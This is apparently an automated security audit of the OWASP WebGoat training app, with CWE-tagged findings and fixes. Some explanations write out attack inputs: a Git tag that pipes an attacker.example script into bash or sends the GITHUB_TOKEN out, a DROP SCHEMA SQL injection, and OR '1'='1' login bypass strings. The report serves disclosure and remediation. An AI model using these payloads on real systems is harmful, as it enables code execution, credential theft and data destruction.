
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:19-31`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Component / supply-chain dependency not pinned)
- **Evidence**:
```yaml
-   name: Checkout git repository
    uses: actions/checkout@v7
...
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All external actions are referenced by mutable branch tags (`v7`, `v3.0.1`, `v1.2.0`) rather than full 40-character commit SHAs. If any of these upstream repositories (or the accounts controlling them) are compromised, or a tag is maliciously moved, the attacker-controlled action code would execute inside this workflow on every push to `main` and every pull request. Because this workflow runs on `push` to the default branch (where a `GITHUB_TOKEN` with write access to the repo may be available depending on workflow permissions), a hijacked action could tamper with the repository or exfiltrate any future secrets added to the workflow. Pinning to commit SHAs (e.g., `actions/checkout@<full-sha>`) eliminates this vector.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in workflow `run` step
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref_name }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
```
- **Explanation**: `${{ github.ref_name }}` is interpolated directly into a `bash` script by the workflow templating engine before the shell runs, so any shell metacharacters in the tag name are executed as commands. The workflow triggers on `push: tags: v*`, and tag names are chosen by whoever pushes the tag. A user with tag-push permission (or a compromised account/token with write access) can push a tag such as `v1"; curl -s https://attacker.example/sh.sh | bash; #` or `v$(curl attacker/$(cat $GITHUB_TOKEN))`. The injected commands run in the release job, which holds `contents: write` and the `GITHUB_TOKEN` (repo write), can exfiltrate the token/secrets (e.g., `DOCKERHUB_TOKEN`), tamper with the build artifacts, or push malicious Docker images to `webgoat/webgoat:latest`. The same untrusted value is also interpolated into the Maven command at line 30 and into action inputs at lines 117 and 124, extending the injection surface. Mitigation: pass the value through an intermediate environment variable (`env: REF_NAME: ${{ github.ref_name }}` and use `"$REF_NAME"`), and validate the tag format against a strict pattern (e.g., `v[0-9]+\.[0-9]+`).

### [MEDIUM] Privileged third-party actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/release.yml:113`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: Push the changes to new branch
          uses: devops-infra/action-commit-push@v1.5.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: The workflow passes the repo-scoped `GITHUB_TOKEN` with `contents: write` and `pull-requests: write` to `devops-infra/action-commit-push@v1.5.0` and `devops-infra/action-pull-request@v1.4.0` (lines 113–115, 121–123). These are third-party community actions from a personal namespace, pinned to mutable version tags rather than a full commit SHA. If the upstream repository or tag is compromised (or the tag is force-moved), arbitrary code runs inside this workflow with write access to the repository, enabling silent tampering of the `main` branch, modification of release artifacts, or exfiltration of repository secrets. All third-party actions in a privileged pipeline should be pinned to immutable commit SHAs (`uses: devops-infra/action-commit-push@<full-sha>`); the same applies to `softprops/action-gh-release@v3`, which also receives the token.

## Dockerfile

### [LOW] Base image referenced by mutable tag instead of digest
- **File**: `Dockerfile:2`
- **CWE**: CWE-1357 (Reliance on Unspecified, Undefined, or Implementation-Defined Behavior) / supply-chain: unpinned dependency
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is pinned only to a mutable tag (`25-jdk-noble`), not to an immutable digest. If the upstream tag is overwritten or compromised, a subsequent build can silently pull attacker-controlled or tampered layers, introducing malicious code into the image (a software supply-chain attack). Pinning with `FROM docker.io/eclipse-temurin@sha256:<digest>` (e.g., via Dependabot/renovate to track updates) removes this risk.

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (known insecure deserialization / RCE CVEs)
- **File**: `pom.xml:112` (version property), used at `pom.xml:146-149` and `pom.xml:333-336`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates the large batch of security fixes shipped in 1.4.18. It is affected by numerous documented CVEs (e.g. CVE-2021-21344, CVE-2021-21345, CVE-2021-21346, CVE-2021-21350, CVE-2020-26258/26259) that allow arbitrary code execution, server-side request forgery, or file deletion when XStream deserializes attacker-controlled XML. Any endpoint in the application that unmarshals user-supplied XML with this library is remotely exploitable for RCE. The version must be raised to at least 1.4.18 (ideally the latest 1.4.x) with a properly configured security framework, or usage replaced.

### [MEDIUM] Vulnerable dependency pinned: commons-collections 3.2.1 (Java deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: The build pins Commons Collections 3.2.1, the version notorious for the `InvokerTransformer`/`Transformer` gadget chains (CVE-2015-6420 / CVE-2015-7501) used in ubiquitous Java deserialization exploits. 3.2.1 is the last 3.x release before the mitigation added in 3.2.2 (which disabled deserialization of the dangerous transformers). If any code path serializes/deserializes Java objects with this library on the classpath, an attacker able to feed a crafted serialized object gains remote code execution. Upgrade to at least 3.2.2 or migrate to `commons-collections4`.

### [LOW] Software composition analysis (dependency-check) disabled by default
- **File**: `pom.xml:832-836`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Component / Insufficiently Protected CI Configuration)
- **Evidence**:
```
<profile>
  <id>owasp</id>
  <activation>
    <activeByDefault>false</activeByDefault>
  </activation>
```
- **Explanation**: The OWASP dependency-check execution (which fails the build on CVSS ≥ 7 findings) is gated behind an opt-in Maven profile that is not active by default. Unless CI explicitly runs `mvn ... -Powasp`, vulnerable dependencies such as the XStream 1.4.5 version pinned here are never detected at build time, allowing known-vulnerable components to ship undetected. The profile (or an equivalent SCA step) should be enabled in the default/CI build.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization Leading to Arbitrary Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```
  46    private void readObject(ObjectInputStream stream) throws Exception {
  47      // unserialize data so taskName and taskAction are available
  48      stream.defaultReadObject();
...
  63      if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
  64          && taskAction.length() < 22) {
  65        log.info("about to execute: {}", taskAction);
  66        try {
  67          Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class implements a `readObject` method that executes `taskAction` — an attacker-controlled field from the serialized stream — via `Runtime.getRuntime().exec()`. Any code path that deserializes attacker-supplied data into this class (e.g., an endpoint accepting a serialized Java object, a vulnerable deserialization endpoint, or this class being used as a gadget) allows remote command execution. An attacker simply crafts a serialized `VulnerableTaskHolder` with a `requestedExecutionTime` within the last 10 minutes (trivially satisfied by generating a fresh payload) and a `taskAction` such as `sleep 5` or `ping <attacker-controlled-host>` to execute OS commands. The `startsWith("sleep")/startsWith("ping")` prefix check and the 22-character length limit only constrain which binary is invoked and the argument length; the attacker still fully controls the command arguments (e.g., target host for `ping`), enabling command/argument injection within those constraints and confirming RCE. Additionally, the presence of a `readObject` "gadget" with side effects makes any endpoint that deserializes this class exploitable regardless of application-level validation. Impact: remote code execution on the server under the application's privileges.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256 (Unprotected Storage of Credentials) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are compared as raw strings, which means user passwords are stored in plaintext in the user store (database). An attacker who gains read access to the database (via SQL injection elsewhere, a backup leak, etc.) obtains every user's credentials directly, and the same credentials often grant access to other systems due to password reuse. Spring Security explicitly deprecates this encoder for production use; a bcrypt/argon2 encoder should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing request (lesson submissions, profile/registration actions, admin operations under `/service/admin/**`) can be forged by a malicious third-party page that the authenticated victim visits. The attacker's page can POST to any endpoint and the browser will automatically attach the victim's `JSESSIONID` session cookie. Since sessions are cookie-based (the logout handler deletes the `JSESSIONID` cookie), there is no SameSite-strict-only mitigation guaranteed, so cross-site state changes succeed.

### [MEDIUM] All HTTP security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes Spring Security's defaults: `X-Content-Type-Options: nosniff`, `X-XSS-Protection`, cache-control, HSTS, and (depending on version) framing protection. The application becomes vulnerable to MIME-sniffing attacks on user-uploaded/served content, clickjacking via iframe embedding (no `X-Frame-Options`/`frame-ancestors`), and caching of authenticated responses by intermediaries. Combined with the disabled CSRF protection, this materially weakens the browser-side defenses.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
"/actuator/**")
    .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is permitted anonymously. Depending on which actuator endpoints are enabled (Spring Boot defaults include `/actuator/health`, and misconfigurations frequently expose `env`, `configprops`, `heapdump`, `mappings`, `beans`), an unauthenticated attacker can enumerate internal configuration, discover all URL mappings (aiding exploitation of other endpoints), and dump heap memory that may contain session identifiers, credentials, or the plaintext passwords stored because of the `NoOpPasswordEncoder` above.

### [LOW] Unauthenticated mail ingestion endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: `POST /mail` accepts messages from any unauthenticated caller. An attacker can spam arbitrary users' mailboxes (the receiving endpoint is public and presumably accepts a recipient parameter) without any authentication or rate-limiting hook in this configuration, and can inject arbitrary content that authenticated users will view when reading their mail — a potential stored-XSS delivery vector depending on how the mail content is rendered. The impact is bounded because reading mail (`GET /mail`) still requires authentication, hence LOW.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-284
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete endpoint is not scoped to the authenticated user's mailbox — it does not take an `Authentication` parameter and calls `mailboxRepository.deleteAll()`, wiping every user's emails, not just the caller's. Any authenticated user (or anonymous attacker, if the route is not covered by the security filter chain) can issue a single `DELETE /mail` request and destroy the mailbox data of all users, causing a complete loss of mailbox data across the application.

### [MEDIUM] Mass assignment allows arbitrary sender/recipient email spoofing
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-915
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The `Email` object is bound directly from the request body and persisted without any validation or server-side determination of the sender or recipient. Any client can POST a JSON body specifying an arbitrary `sender` (impersonating another user or the system, e.g. password-reset mails used in lessons) and an arbitrary `recipient` (delivering mail into any other user's mailbox, since `GET /mail` renders emails where `recipient == authentication.getName()`). This enables phishing/social-engineering attacks against other users within the application and breaks the trust of the mailbox contents. Only `time` is server-controlled; all other fields, including identity fields, are attacker-controlled.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate` with no validation or parameterization (DDL cannot be parameterized anyway). A username containing a double quote and SQL syntax — e.g. `foo" authorization dba; DROP SCHEMA public CASCADE;--` — breaks out of the quoted identifier and lets an attacker execute arbitrary SQL statements against the database. Since `addUser()` accepts the username as a raw `String` with no sanitization in this class, any registration path reaching this method with an unvalidated username yields full SQL injection, leading to data exfiltration or destruction. The username must be strictly validated (e.g. `^[a-zA-Z0-9_]+$`) before being used in DDL.

### [MEDIUM] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 (CWE-916)
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are persisted in clear text, as documented by the method's own Javadoc referencing `NoOpPasswordEncoder`. Any database read (SQL injection, backup leak, log exposure of the user table) immediately discloses every user's credentials, and the same password is often reused elsewhere. Even in a deliberately vulnerable training application, a password-reset path that stores plaintext credentials is a concrete cryptographic/credential-storage weakness; passwords should be hashed with a strong adaptive KDF (BCrypt/Argon2) before storage.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security question verification bypass via omitting expected parameter keys
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The verification logic only validates an answer when its expected key (`secQuestion0`/`secQuestion1`) is present, and the answers are never actually required. An attacker can submit a map of the correct *size* (2 entries) using arbitrary other keys — e.g. `secQuestion2=anything&secQuestion3=anything` — so both `containsKey` checks are false, all validation is skipped, and `verifyAccount` returns `true`. This lets an attacker pass the account-verification step (account recovery / auth bypass) without knowing any security answer. Additionally, the `userId` parameter is completely ignored, so verification is not tied to the account being recovered, and answers are compared with `equals()` (case-sensitive exact match) rather than a proper secret check — but the key-omission bypass is the concrete exploitable flaw.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation in prepared statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the query is built by concatenating the attacker-controlled `password_login` parameter directly into the SQL string, so the statement is compiled with the injection already embedded. The `username_login` check (`!"Larry".equals(username_login)`) blocks injection via the username, but the password field is unvalidated. An attacker submits `username_login=Larry` and `password_login=' OR '1'='1` (or `' OR 1=1 --`), producing:
  `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`
  The `OR '1'='1'` makes the WHERE clause true, the query returns a row, and the endpoint responds with the challenge flag (`flags.getFlag(5)`), bypassing authentication. Depending on the underlying database (HSQLDB/MySQL in WebGoat), stacked queries or UNION-based payloads could also be used to read arbitrary data from the database. The fix is to bind `username_login` and `password_login` as parameters with `?` placeholders via `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key pairs generated with weak (low) public exponents
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-43`
- **CWE**: CWE-326
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
keyPairGenerator.initialize(kpgSpec);
```
- **Explanation**: The key-generation code randomly selects the RSA public exponent from a list that includes 3, 5, 17, and 257 instead of always using the standard 65537. Low public exponents such as e=3 are a well-known cryptographic weakness: they enable classic attacks against RSA, including low-exponent encryption attacks (recovering plaintext when the same short message is sent to multiple recipients without proper padding) and Bleichenbacher-style RSA signature forgery against implementations that do not strictly validate PKCS#1 v1.5 padding. Any key pair produced by `generateKeyPair()` has a ~80% chance of using a non-standard, weak exponent. The code should always use `RSAKeyGenParameterSpec.F4` (65537) as the public exponent.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [LOW] Use of cryptographically broken hash function MD5
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes an unsalted MD5 digest of a secret value and returns the hex digest to the client. MD5 is a broken hash function with fast brute-force/preimage tooling; any attacker who obtains such a hash of a weak/low-entropy secret (here the secret is drawn from a hardcoded dictionary `SECRETS` of five common passwords, so it falls to an instant dictionary attack) can recover the plaintext. In a real application this pattern (fast, unsalted, broken digest of a secret/password) enables offline cracking and hash-collision-based forgery. Note: in this specific file the weakness is intentional, as WebGoat is a deliberately vulnerable training application — the lesson exists precisely to demonstrate cracking an unsalted MD5 hash — so the practical impact is confined to the exercise itself.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure Deserialization of User-Controlled Input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The endpoint deserializes a Base64-encoded, attacker-supplied request parameter directly with native `ObjectInputStream` (`ois.readObject()`), with no deserialization filter (no `ObjectInputFilter` / `resolveClass` allow-list). The `instanceof VulnerableTaskHolder` check happens *after* `readObject()`, so it provides no protection: arbitrary gadget classes available on the application classpath are fully instantiated and their `readObject()` logic executed during deserialization, before the type check ever runs. `VulnerableTaskHolder` itself is a known command-execution gadget (it executes a stored command in `readObject()`), so an attacker can POST a crafted serialized payload to `/InsecureDeserialization/task` and achieve remote code execution on the server. Even ignoring that specific gadget, any other gadget chain on the classpath (e.g., Commons-Collections-style chains) would be usable. Impact: unauthenticated (lesson-scoped) remote code execution. The fix is to use a strict deserialization allow-list filter or a safe serialization format, not a post-hoc type check.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, sequentially generated session identifiers
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-344 (Use of Invariant Value in a Security Context) / CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are produced by a monotonically increasing counter (`++id`) concatenated with the current epoch timestamp. Once an attacker observes a single legitimate session ID (e.g., their own), they know the base counter value and can enumerate subsequent IDs by simply incrementing the counter and pairing it with a nearby timestamp (`Math.abs(id+1)-<timestamp>`). Since the provider accepts any ID present in the shared `sessions` queue (line 40-44), an attacker who guesses or brute-forces a recently issued, still-active ID is authenticated as that victim — a direct session hijack. A cryptographically random value (e.g., `SecureRandom` with 128+ bits of entropy) should be used instead.

### [HIGH] Probabilistic authentication grants authenticated sessions by chance
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: Authentication is not based on any credential verification: on a random 25% probability (`nextDouble() >= 0.75`, since the predicate is `pr < 0.75`), a brand-new session is created and immediately marked `authenticated(true)` and registered as valid. Any unauthenticated request can trigger this path (line 50), so an attacker repeatedly issuing requests without credentials will obtain an authenticated session after a handful of attempts. Authentication decisions must never depend on randomness; the session should only be marked authenticated after successful credential validation.

### [LOW] Thread-unsafe session store enables race conditions in authentication check
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24,40-44,63-68`
- **CWE**: CWE-362 (Race Condition)
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
...
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
```
- **Explanation**: The provider is `@ApplicationScope` (a single shared instance) but uses a non-thread-safe `LinkedList` with unsynchronized `contains`/`add`/`remove` operations. Concurrent requests can corrupt the internal queue structure or observe inconsistent state, potentially causing a `contains` check to behave unpredictably or the queue to drop/loop entries. Under concurrent load this can lead to undefined authentication behavior; a concurrent collection (e.g., `ConcurrentLinkedQueue`) or synchronization should be used.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing authorization check on profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  // we will persist in the session object for now in case we want to refer back or use it later
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes a user-controlled `userId` path variable and a JSON body containing `userId`, `color`, and `role`, and modifies the profile for that ID without ever verifying that the ID belongs to the authenticated user (`authUserId` is read but never enforced as an authorization gate — the code even *fails* the request only when the submitted ID matches the authenticated user). Any authenticated user can supply another user's ID and change that user's `role` and `color` attributes, i.e., a horizontal privilege escalation / broken access control (IDOR). Because the modified profile (including the attacker-chosen `role`) is persisted in the session (`userSessionData.setValue(...)`), the tampered data can be consumed by later application logic, amplifying the impact beyond a single request. The fix is to enforce a server-side authorization check that the target `userId` corresponds to the authenticated principal (or that the principal holds an admin role permitting the modification) before applying any changes.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference / Broken Access Control on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The endpoint takes a user-supplied `userId` path variable and returns the profile data of another user without performing any horizontal (object-level) authorization check — the code even acknowledges this in the comment. Any session authenticated as user "tom" can request `/IDOR/profile/2342388` and retrieve the profile of a different user (the profile map is returned in the response output). An attacker only needs to know or guess the victim's user ID, enabling unauthorized disclosure of another user's data. The fix is to verify server-side that the authenticated user is authorized to view the requested profile before returning it.

(Note: this file is part of the OWASP WebGoat training application, where this flaw is intentionally present as a lesson; in a production codebase this would be a genuine high-severity access control vulnerability.)

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5nhSkxCXZkKRy4";
...
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: The HMAC-SHA512 signing key is hardcoded in the source. Anyone with access to the code (or the compiled artifact) can forge arbitrary JWTs — including tokens with `user: "Tom"` and `admin: "true"` — and have them pass signature verification in both `checkout` and `newToken`. This completely defeats the token-based access control of the endpoint.

### [HIGH] Refresh token not bound to the user, enabling privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:117-133`
- **CWE**: CWE-613 (Insufficient Session Expiration) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
Jwt<Header, Claims> jwt =
    Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
user = (String) jwt.getBody().get("user");
refreshToken = (String) json.get("refresh_token");
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
...
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The refresh flow accepts an **expired** JWT (the `ExpiredJwtException` handler still extracts the `user` claim and continues) and never verifies that the presented refresh token was actually issued to that user — `validRefreshTokens` is a flat list with no user binding. An attacker who logs in as the low-privilege user "Jerry" (obtaining a valid refresh token) can replay that refresh token together with an expired JWT of the privileged user "Tom" and receive a freshly signed access token for Tom, escalating privileges across accounts.

### [HIGH] Hardcoded plaintext password for user authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45,61`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
...
if ("Jerry".equalsIgnoreCase(user) && PASSWORD.equals(password)) {
```
- **Explanation**: The login credential is hardcoded in a public `static final` field, exposing it to anyone with read access to the source or bytecode. It grants the attacker a valid account ("Jerry") whose refresh token is the stepping stone for the cross-user refresh attack above.

### [MEDIUM] Issued access tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: No `setExpiration` is set, so issued access tokens are valid indefinitely and cannot be revoked; the `iat` is also set 10 days in the future, corrupting any time-based validation. A stolen token remains usable forever, amplifying the impact of the hardcoded-key and refresh-flow flaws above.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signed with a hardcoded, dictionary-derivable secret (brute-forceable)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
...
.signWith(SignatureAlgorithm.HS256, JWT_SECRET)
```
